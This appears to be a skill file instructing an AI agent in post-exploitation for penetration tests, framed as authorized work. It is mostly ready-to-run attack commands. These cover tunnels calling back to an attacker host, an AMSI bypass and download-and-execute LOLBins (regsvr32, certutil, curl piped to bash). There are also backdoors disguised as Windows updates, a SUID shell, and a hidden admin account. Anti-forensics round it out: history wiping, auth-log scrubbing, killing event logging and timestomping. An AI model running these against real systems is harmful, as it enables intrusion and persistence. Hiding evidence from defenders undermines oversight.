---
name: 06c-persistence-evasion-and-covering-tracks
description: Maintaining access and staying hidden in an authorized pentest — pivoting/tunneling (Ligolo-ng, Chisel, proxychains, SSH/netsh forwards), AV/EDR and network evasion (AMSI/ETW patching, LOLBins, obfuscation), Windows/Linux/AD/cloud persistence (services, tasks, WMI, SSH keys, systemd, Golden ticket, C2 beacons), and anti-forensics/covering tracks. Use to keep a foothold, evade defenses, and demonstrate persistence — always logged for cleanup.
---

# Phase 06c — Persistence, Evasion, Pivoting & Covering Tracks

Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed..

Imported from the user's Pentest Execution Framework (06_Post_Exploitation: pivoting, defense_evasion, windows/linux persistence, covering_tracks).

> Authorized, in-scope engagements only — verify the target is within the loaded engagement's scope/ROE before use. Runnable examples use placeholder targets, not real third parties. **Rule of cleanup: log every backdoor, its location, name, and removal command — you are legally required to remove all of it in Phase 07.**

## Pivoting & tunneling
```bash
# Ligolo-ng (modern, no proxychains — full TUN)
sudo ip tuntap add user root mode tun ligolo; sudo ip link set ligolo up; ./proxy -selfcert
./agent -connect <ATTACKER_IP>:11601 -ignore-cert       # on pivot
# in proxy: session → start ; then: sudo ip route add 10.10.20.0/24 dev ligolo
# Chisel SOCKS
./chisel server -p 8000 --reverse -v ; ./chisel client <ATTACKER_IP>:8000 R:socks
proxychains nmap -sT -Pn -p445,3389 10.10.20.0/24        # proxychains is TCP-only: -sT -Pn
```
Check `ip a`/`ipconfig /all` for dual-homing first. Native: `ssh -D 1080 -N -f user@<PIVOT>`, `sshuttle -r user@<PIVOT> 10.10.20.0/24`, Windows `netsh interface portproxy add v4tov4 listenport=8080 connectport=80 connectaddress=<INTERNAL_IP>`.

## Defense evasion
- **Enumerate defenses first:** `sc query windefend`, check Sysmon/EDR. Memory over disk — a raw msfvenom `.exe` on disk is caught by 99% of AV.
```powershell
# AMSI/ETW patch (chunk/obfuscate the string — the literal is signatured)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Add-MpPreference -ExclusionPath "C:\Temp\Loot"           # if admin
```
- Payload prep on an isolated VM: ThreatCheck (finds signatured offset), ScareCrow (EDR-unhooking loader), PyArmor.
- Network: `nmap -D RND:10`, `-f`, `-g 53`, `-T2`; C2 with 20-30% jitter; WAF bypass via `X-Forwarded-For: 127.0.0.1`.
- **LOLBins:** MSBuild `.csproj`, Squiblydoo `regsvr32 /i:http://.../payload.sct scrobj.dll`, `certutil -urlcache -split -f`, `powershell -nop -w hidden -ep bypass -enc <B64>`; Linux `curl ...|bash`, `python3 -c "exec(urllib...)"`.

## Windows & AD persistence
```cmd
reg add "HKLM\...\Run" /v JavaUpdate /t REG_SZ /d "C:\Temp\p.exe" /f
sc create WindowsUpdateSvc binpath= "cmd /k C:\Temp\p.exe" start= auto obj= LocalSystem
schtasks /create /sc onstart /tn WindowsDefenderUpdate /tr C:\Temp\p.exe /ru SYSTEM /f
```
Advanced: WMI event subscriptions, IFEO debugger hijack, COM hijack (HKCU CLSID), BITS jobs, RID hijack, sethc.exe swap, hidden admin (`net user support Pass123! /add` + SpecialAccounts UserList=0 + enable RDP). AD: Golden ticket (`impacket-ticketer`), DCSync-ACL backdoor, AdminSDHolder, DSRM sync, Skeleton Key, Sliver beacon (`generate beacon --http ... --jitter 10`). **Redundancy: two is one, one is none.**

## Linux & cloud persistence
```bash
echo "<PUBKEY>" >> ~/.ssh/authorized_keys                       # fastest
(crontab -l 2>/dev/null; echo "@reboot /tmp/p.elf") | crontab -
cp /bin/bash /var/tmp/.bash && chmod +s /var/tmp/.bash          # SUID → /var/tmp/.bash -p
```
systemd `.service` (Restart=always), `.bashrc` append, APT `apt.conf.d` hook, MOTD, PAM poisoning, LKM rootkit (Diamorphine), web shells. Cloud: rogue AWS access key, `sts:AssumeRole` inline policy, Azure runbook; container escape via host mount.

## Covering tracks (anti-forensics)
- **Never delete whole logs** (missing log = instant SOC alert). Surgically scrub only your artifacts.
```bash
# Linux
unset HISTFILE; export HISTSIZE=0; history -c
sed -i '/<ATTACKER_IP>/d' /var/log/auth.log
shred -zvu /tmp/linpeas.sh ; touch -r /bin/ls /tmp/payload.elf
```
```
:: Windows — surgical, not "wevtutil cl"
Invoke-Phant0m   (kill EventLog threads)   |  mimikatz event::drop
sdelete64.exe -z -s -q C:\Temp\payload.exe ; del /q /f C:\Windows\Prefetch\PAYLOAD*.pf
timestomp C:\Temp\backdoor.exe -f C:\Windows\System32\cmd.exe
```
Timestomp backdoors to match legit files; clear PSReadLine/UserAssist/RDP history for your own session.

## References
Ligolo-ng, LOLBAS, GTFOBins, Hexacorn, MITRE ATT&CK T1070, HackTricks (pivoting/AV-bypass/persistence/anti-forensics).
